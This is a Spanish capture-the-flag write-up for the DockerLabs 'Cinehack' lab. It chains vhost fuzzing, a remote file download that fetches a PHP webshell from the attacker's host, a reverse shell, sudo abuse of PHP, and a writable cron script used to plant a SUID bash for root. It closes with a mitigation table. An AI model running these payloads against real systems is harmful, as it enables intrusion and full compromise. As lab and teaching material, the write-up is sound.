# Cinehack — DockerLabs Writeup

**Platform:** DockerLabs | **Difficulty:** mid | **Target IP:** 172.17.0.2

## Descripcion

Laboratorio para practicar la explotación de un servicio web y escalada de privilegios abusando de tareas cron.

## Attack chain

**Nmap → Enumeración de Vhosts (ffuf) → Descubrimiento de aplicación Flask/PHP → RFI (Remote File Inclusion) → RCE → Reverse Shell (www-data) → Sudo Abuse (PHP) → Boss → Abuso de tarea periódica (Cron / Race Condition) → SUID Bash → Root**

## 1. Reconocimiento

### Escaneo de puertos

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/cinehack]
└─$ nmap -sV -sC -p- 172.17.0.2
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-29 18:55 -0300
Nmap scan report for 172.17.0.2
Host is up (0.0000070s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Bienvenido a Cinema DL
MAC Address: E2:9A:EE:5D:0E:AD (Unknown)
```

Solo el puerto 80 (HTTP) está abierto. El título de la página ("Cinema DL") sugiere que el nombre del sitio es temático y probablemente exista un vhost asociado.

### Página por defecto

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/cinehack]
└─$ curl 172.17.0.2
<!DOCTYPE html>
<html lang="en">
<head>
    <title>Bienvenido a Cinema DL</title>
</head>
<body>
    <main>
        <h1>¡Bienvenido a Cinema DL!</h1>
        <p>Tu portal para explorar las mejores películas y estrenos.</p>
        <p>Para más información, visita nuestra página de <a href="#">cartelera</a>.</p>
    </main>
</body>
</html>
```
![pagina](./images/pagina.png)

Página estática, sin JS externo ni comentarios, y el link a "cartelera" no es funcional (`href="#"`). No hay nada más que enumerar acá — toca buscar un vhost.

## 2. Descubrimiento del vhost

Un primer intento con `cinehack.dl` como dominio base no dio resultados:

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/cinehack]
└─$ ffuf -u http://172.17.0.2/ -H "Host: FUZZ.cinehack.dl" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 1796
:: Progress: [4989/4989] :: Job [1/1] :: 49 req/sec :: Duration: [0:00:04] :: Errors: 0 ::
```

Probando con `cinema.dl` (sacado del título de la página):

```
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/cinehack]
└─$ ffuf -u http://172.17.0.2/ -H "Host: FUZZ.cinema.dl" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 1796
www                     [Status: 200, Size: 7502, Words: 2687, Lines: 238, Duration: 6ms]
:: Progress: [4989/4989] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::
```

Se encontró el vhost **`www.cinema.dl`**, con una respuesta de 7502 bytes (distinta al tamaño 1796 de la página por defecto, filtrado con `-fs`).

```bash
echo "172.17.0.2 www.cinema.dl" | sudo tee -a /etc/hosts
```

## 3. Enumeración de la aplicación web

El sitio real es una página de un cine ficticio ("Cine Profesional") con una película disponible para reservar

![pagina](./images/cine.png)

*El tiempo que tenemos*, cuyo enlace lleva a `reserva.html`.

![pagina](./images/reserva.png)

Revisando el código fuente de `reserva.html`, se encontró este fragmento de JavaScript dentro del handler del botón "Reservar asientos":

```javascript
const problemUrl = 'http://tusitio.com/uploads/webshell.php'; // URL maliciosa
document.getElementById('problem_url').value = problemUrl;
```

El formulario de reserva (`method="POST"`, acción `reservation.php`) incluye un campo oculto `problem_url` que el propio desarrollador deja pre-cargado con una URL apuntando a un "webshell" — una pista bastante directa de que el backend descarga el contenido de esa URL (RFI).

```html
        <!-- Popup para reserva -->
        <div id="popup" class="popup">
            <div class="popup-content">
                <button id="close-popup" class="close-popup">X</button>
                <h2>Confirmar Reserva</h2>
                <form action="reservation.php" method="POST">
                    <label for="name">Nombre:</label>
                    <input type="text" id="name" name="name" required>

                    <label for="email">Correo electrónico:</label>
                    <input type="email" id="email" name="email" required>

                    <label for="phone">Teléfono:</label>
                    <input type="tel" id="phone" name="phone" required>

                    <!-- Campo oculto para URL maliciosa -->
                    <input type="hidden" id="problem_url" name="problem_url" value="">

                    <button type="submit">Confirmar</button>
                </form>
            </div>
        </div>
```
## 4. Explotación: RFI vía `problem_url`

### Preparación del servidor propio

```bash
mkdir -p /tmp/shell && cd /tmp/shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
python3 -m http.server 8000
```

### Primer intento (sin éxito) — enviado por POST

Siguiendo el `method="POST"` del formulario HTML:

```
┌──(mariano㉿Kaotic)-[/tmp/shell]
└─$ curl -X POST http://www.cinema.dl/reservation.php \
  -d "name=Juan&email=test@test.com&phone=123456789&problem_url=http://172.17.0.1:8000/shell.php"
```

El log del `http.server` propio no mostró ninguna petición entrante. Tras descartar varias hipótesis (ejecución diferida por cron, nombres de parámetro distintos, SSRF ciego vía ICMP/tcpdump sobre `docker0`), se confirmó que **no había ninguna actividad del lado del servidor** con el envío por POST.

### Vector real: el mismo parámetro, pero por GET

A pesar de que el HTML define `method="POST"`, el backend resultó estar leyendo el parámetro desde `$_GET` (confirmado más adelante con el código fuente). Enviándolo como query string sí dispara la descarga:

```
┌──(mariano㉿Kaotic)-[~]
└─$ curl "http://cinema.dl/reservation.php?problem_url=http://172.17.0.1:8000/shell.php&name=Juan&email=test@test.com&phone=123456789"
```

En el log del servidor propio:

```
┌──(mariano㉿Kaotic)-[/tmp/shell]
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
172.17.0.2 - - [03/Dec/2026 19:39:18] "GET /shell.php HTTP/1.1" 200 -
```

Confirmado: el backend descarga archivos remotos indicados en `problem_url`, pero solo si se envían por GET.

### Localizando el archivo subido

El fuzzing de directorios estándar (`/uploads/`, `/files/`, `/downloads/`, `/tmp/`, `/cache/`, `/img/`, `/images/`, `/assets/`...) no reveló la ubicación del archivo descargado — todos devolvían 404. Probar `include()`/`php://filter` para RCE inmediato o lectura de código tampoco dio señales en el momento.

La pista clave estaba en los datos **visuales** del sitio, no en el código: el póster de la película usado en `reserva.html` corresponde a la película real *"El tiempo que tenemos"* (2024), protagonizada por **Andrew Garfield** y **Florence Pugh** — mientras que el HTML del sitio usa nombres de actores ficticios ("Ana López", "Carlos Martínez") como distractor.

Fuzzing con una wordlist armada a partir del nombre del actor real:

```
┌──(mariano㉿Kaotic)-[/tmp/shell]
└─$ gobuster dir -u http://www.cinema.dl/ -w /tmp/wordlist_garfield.txt -x php,html,txt -t 20
===============================================================
andrewgarfield       (Status: 301) [Size: 323] [--> http://www.cinema.dl/andrewgarfield/]
Progress: 36 / 36 (100.00%)
===============================================================
```

Esa carpeta tenía **directory listing habilitado**, exponiendo todos los archivos subidos vía el RFI:

```
┌──(mariano㉿Kaotic)-[/tmp/shell]
└─$ curl http://www.cinema.dl/andrewgarfield/
<h1>Index of /andrewgarfield</h1>
resource=reservation.php   2026-12-04 01:56   4.3K
shell.php                  2025-01-16 10:39   114
webshell.php                2026-12-04 02:10   31
```

### Confirmando RCE

```
┌──(mariano㉿Kaotic)-[/tmp/shell]
└─$ curl "http://www.cinema.dl/andrewgarfield/webshell.php?cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmado. Reverse shell completa:

```bash
nc -lvnp 4444
```

```
www-data@dockerlabs:/var/www/cinema.dl/andrewgarfield$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@dockerlabs:/var/www/cinema.dl/andrewgarfield$ whoami
www-data
```

### Código fuente confirmado

Usando el mismo RFI con el wrapper `php://filter/convert.base64-encode/resource=reservation.php`, se logró listar el archivo `resource=reservation.php` en la carpeta (quedó guardado con ese nombre literal). Leyéndolo con `cat` y decodificando en base64, se confirmó toda la lógica deducida por fuzzing: lectura del parámetro por `$_GET['problem_url']`, descarga con `file_get_contents()`, y guardado con `basename($problem_url)` dentro de la carpeta fija `andrewgarfield/` vía `file_put_contents()`.

## 5. Escalada de privilegios: www-data → boss

```
www-data@dockerlabs:/var/www$ sudo -l
Matching Defaults entries for www-data on dockerlabs:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on dockerlabs:
    (boss) NOPASSWD: /bin/php
```

`www-data` puede ejecutar `/bin/php` como el usuario `boss` sin contraseña. Usando PHP para abrir una shell con esos privilegios:

```bash
sudo -u boss /bin/php -r "system('/bin/bash');"
```

```
boss@dockerlabs:/var/www$ id
uid=1001(boss) gid=1001(boss) groups=1001(boss),100(users)
boss@dockerlabs:/var/www$ whoami
boss
```

> **Nota:** existe un script (`/opt/update.sh`), ejecutado periódicamente como root, que mata cualquier proceso perteneciente al usuario `boss` (`pkill -u boss`). Por eso las sesiones como `boss` suelen cortarse después de unos segundos — hay que actuar rápido.

## 6. Escalada de privilegios: boss → root

### Enumeración del proceso principal

```
boss@dockerlabs:/var/www$ ps aux
root           1  0.0  0.0   2808  1872 ?        Ss   07:31   0:00 /bin/sh -c service apache2 start && service cron start && while true; do /var/spool/cron/crontabs/root.sh; sleep 60; done
root          41  0.0  0.0   3816  2000 ?        Ss   07:31   0:00 /usr/sbin/cron -P
root        5983  0.0  0.0   2704  1708 ?        S    20:17   0:00 sleep 60
```

El proceso PID 1 (root) ejecuta `/var/spool/cron/crontabs/root.sh` en un bucle infinito, una vez cada 60 segundos.

### Contenido de root.sh

```
boss@dockerlabs:/var/www$ ls -la /var/spool/cron/crontabs/
dr-xrwx--T 1 boss crontab 4096 Jan 16  2025 .
drwxr-xr-x 1 root root    4096 Jan 15  2025 ..
-rwxr-xr-x 1 root crontab 1186 Jan 16  2025 root.sh

boss@dockerlabs:/var/www$ cat /var/spool/cron/crontabs/root.sh
...
/opt/update.sh
/tmp/script.sh
```

```
boss@dockerlabs:/var/www$ ls -la /opt/update.sh
-rwxr-xr-x 1 root root 741 Jan 15  2025 /opt/update.sh

boss@dockerlabs:/var/www$ ls -la /tmp/script.sh
ls: cannot access '/tmp/script.sh': No such file or directory
```

- `/opt/update.sh` pertenece a root y no es escribible por `boss` (además, es el responsable de matar las sesiones de `boss`).
- `/tmp/script.sh` **no existe**, y `/tmp` es escribible por cualquier usuario.

### Explotación de la carrera (race condition)

```bash
cat > /tmp/script.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash2
chmod 4755 /tmp/rootbash2
EOF
chmod +x /tmp/script.sh
```

Tras esperar el ciclo del bucle (~60 segundos), `root.sh` ejecuta `/tmp/script.sh` como root, generando un binario bash con SUID propiedad de root:

```
boss@dockerlabs:/var/www$ ls -la /tmp/rootbash2
-rwsr-xr-x 1 root root 1446024 Dec  5 21:15 /tmp/rootbash2
```

Desde la sesión estable de `www-data`:

```
www-data@dockerlabs:/var/www$ /tmp/rootbash2 -p
rootbash2-5.2# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=1001(boss) groups=1001(boss),33(www-data)
rootbash2-5.2# whoami
root
```

### De EUID a UID real

El bash con SUID solo otorga privilegios **efectivos** de root (`euid=0`), pero el UID real sigue siendo `www-data`. Herramientas como `su` o `crontab -u` verifican el UID real y rechazan el acceso:

```
rootbash2-5.2# su root
Password:
su: Authentication failure

rootbash2-5.2# crontab -u boss -l
must be privileged to use -u
```

Para igualar ambos (UID real = UID efectivo = 0):

```
rootbash2-5.2# python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@dockerlabs:/var/www# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root completo y confirmado.**

# Conclusión

La máquina **Cinehack** combina dos fases bien diferenciadas:

1. **Explotación web:** descubrimiento del vhost `www.cinema.dl` mediante FFUF y explotación de una descarga remota de archivos a través del parámetro `problem_url`. El backend utiliza `file_get_contents()` para descargar contenido sin validación, permitiendo subir una webshell y obtener RCE como `www-data`.
2. **Escalada de privilegios:** abuso de permisos sudo sobre `/bin/php` para obtener acceso como `boss`. Posteriormente, una tarea periódica ejecutada como root invoca un script inexistente en `/tmp`, permitiendo crear un Bash SUID y conseguir privilegios efectivos de root.

| Vulnerabilidad / Técnica | Impacto | Mitigación |
| --- | --- | --- |
| **Descarga remota de archivos sin validación (`problem_url`)** | Permite descargar archivos arbitrarios desde URLs controladas por el atacante y obtener RCE al acceder a una webshell almacenada en el servidor. | Validar estrictamente las URLs, restringir destinos mediante allowlists y evitar almacenar contenido ejecutable en directorios públicos. |
| **Sudo mal configurado (`/bin/php`)** | Permite a `www-data` ejecutar PHP como `boss`, facilitando una escalada de privilegios. | Aplicar el principio de mínimo privilegio y restringir comandos y argumentos permitidos mediante sudo. |
| **Ejecución de scripts privilegiados desde `/tmp`** | Permite a `boss` crear un script ejecutado como root y generar un binario Bash SUID, obteniendo privilegios efectivos de root. | No ejecutar scripts desde directorios escribibles por usuarios no privilegiados y utilizar rutas controladas con permisos restrictivos. |
| **Directory Listing habilitado** | Expone archivos almacenados en el directorio de subida, incluyendo recursos potencialmente ejecutables. | Deshabilitar el listado de directorios y restringir el acceso a archivos subidos. |

## Recomendaciones generales

- Validar y restringir las URLs utilizadas para descargar archivos, evitando mecanismos de descarga arbitraria.
- No almacenar archivos potencialmente ejecutables en directorios accesibles desde la web.
- Aplicar el principio de mínimo privilegio en las reglas sudo.
- Evitar ejecutar scripts privilegiados desde directorios temporales o modificables por usuarios.
- Revisar periódicamente permisos SUID, tareas programadas y procesos ejecutados como root.
- Deshabilitar el listado de directorios y limitar la exposición de archivos internos.









